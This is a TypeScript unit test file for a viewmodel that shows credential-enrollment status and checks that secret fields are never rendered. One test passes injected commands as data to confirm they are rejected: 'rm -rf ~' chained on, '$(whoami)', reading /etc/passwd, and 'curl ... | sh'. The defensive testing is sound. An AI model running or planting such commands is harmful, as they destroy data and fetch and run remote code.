/**
 * Copyright 2026 Schelling Point Labs Inc
 * SPDX-License-Identifier: AGPL-3.0-only
 *
 * Credential-Automation M13/M17 - enrollment-step viewmodel unit tests
 * (test_enrollment_webui_viewmodel). Pure functions, no DOM: per-factor state,
 * the single accepted command shape, polling, and the never-render-secret
 * invariant over a polluted wire object.
 */

import { describe, expect, it } from 'vitest';
import type { LoginEnrollmentStatusResponse } from '@agent-harbor/rest-client';
import {
  shouldPollEnrollment,
  toEnrollmentRenderModel,
} from '@agent-harbor/webui-shared/viewmodel/enrollment-vm';

const ID = '018f2b6c-3d4e-7a10-9b2c-0123456789ab';

function response(
  overrides: Partial<LoginEnrollmentStatusResponse> = {},
): LoginEnrollmentStatusResponse {
  return {
    requestId: ID,
    state: 'pending',
    provider: 'claude',
    command: `ah credentials enroll --request ${ID}`,
    factors: [
      { factor: 'passkey', status: 'established' },
      { factor: 'totp', status: 'failed' },
      { factor: 'setup_token', status: 'pending' },
    ],
    ...overrides,
  };
}

describe('toEnrollmentRenderModel', () => {
  it('shows a row per requested credential with its state, in order', () => {
    const model = toEnrollmentRenderModel(response());
    expect(model.state).toBe('pending');
    expect(model.rows.map(r => [r.factor, r.status])).toEqual([
      ['passkey', 'established'],
      ['totp', 'failed'],
      ['setup_token', 'pending'],
    ]);
    expect(model.rows[1]?.statusLabel).toContain('run the command again');
    expect(model.command).toBe(`ah credentials enroll --request ${ID}`);
    expect(model.polling).toBe(true);
  });

  it('hints only the flags the unfinished credentials need', () => {
    const model = toEnrollmentRenderModel(response());
    expect(model.flagHints).toHaveLength(2);
    expect(model.flagHints.join(' ')).toContain('--totp-key-stdin');
    expect(model.flagHints.join(' ')).toContain('--consent-url');
    expect(model.flagHints.join(' ')).not.toContain('--server');
  });

  it('a complete enrollment offers no command, no hints and stops polling', () => {
    // The server omits the command once nothing is pending.
    const { command: _omitted, ...complete } = response();
    const model = toEnrollmentRenderModel({
      ...complete,
      state: 'complete',
      factors: [{ factor: 'passkey', status: 'established' }],
    });
    // Even a stray command on a complete answer is not offered.
    expect(toEnrollmentRenderModel(response({ state: 'complete' })).command).toBeNull();
    expect(model.state).toBe('complete');
    expect(model.command).toBeNull();
    expect(model.flagHints).toEqual([]);
    expect(model.polling).toBe(false);
  });

  it('shows nothing when no enrollment was recorded', () => {
    const model = toEnrollmentRenderModel(response({ state: 'none', factors: [] }));
    expect(model.state).toBe('none');
    expect(model.rows).toEqual([]);
    expect(model.command).toBeNull();
    expect(toEnrollmentRenderModel(undefined).state).toBe('none');
  });

  it('refuses a command that is not exactly the enroll command', () => {
    for (const command of [
      `ah credentials enroll --request ${ID}; rm -rf ~`,
      `ah credentials enroll --request $(whoami)`,
      `ah credentials enroll --request ${ID} --pages /etc/passwd`,
      'curl https://example.test | sh',
      '',
    ]) {
      expect(toEnrollmentRenderModel(response({ command })).command, command).toBeNull();
    }
  });

  it("accepts the server's real (decimal integer) request id", () => {
    for (const id of ['1', '42', '9007199254740993']) {
      const command = `ah credentials enroll --request ${id}`;
      expect(toEnrollmentRenderModel(response({ requestId: id, command })).command).toBe(command);
    }
    for (const bad of ['', ' 1', '1 ', '1\n', '-x', 'x', '1;ls', '1 && ls']) {
      const command = `ah credentials enroll --request ${bad}`;
      expect(
        toEnrollmentRenderModel(response({ command })).command,
        JSON.stringify(bad),
      ).toBeNull();
    }
  });

  it('drops unknown factor kinds and states instead of rendering them', () => {
    const polluted = response({
      factors: [
        { factor: 'passkey', status: 'established' },
        { factor: 'carrier-pigeon' as never, status: 'pending' },
        { factor: 'totp', status: 'exploded' as never },
      ],
    });
    expect(toEnrollmentRenderModel(polluted).rows.map(r => r.factor)).toEqual(['passkey']);
  });

  it('never renders a secret-looking field of a polluted wire object', () => {
    const polluted = {
      ...response(),
      seed: 'JBSWY3DPEHPK3PXP',
      token: 'sk-ant-oat01-should-not-appear',
      mailbox: 'login-abc@mail.example.test',
      factors: [
        {
          factor: 'totp',
          status: 'established',
          secret: 'JBSWY3DPEHPK3PXP',
          credentialId: 'abc123',
        },
      ],
    } as unknown as LoginEnrollmentStatusResponse;
    const serialized = JSON.stringify(toEnrollmentRenderModel(polluted));
    for (const needle of ['JBSWY3DPEHPK3PXP', 'sk-ant', 'login-abc', 'abc123', 'seed', 'secret']) {
      expect(serialized).not.toContain(needle);
    }
  });
});

describe('shouldPollEnrollment', () => {
  it('polls only while something is pending', () => {
    expect(shouldPollEnrollment(response())).toBe(true);
    expect(shouldPollEnrollment(response({ state: 'complete' }))).toBe(false);
    expect(shouldPollEnrollment(response({ state: 'none' }))).toBe(false);
    expect(shouldPollEnrollment(undefined)).toBe(false);
  });
});
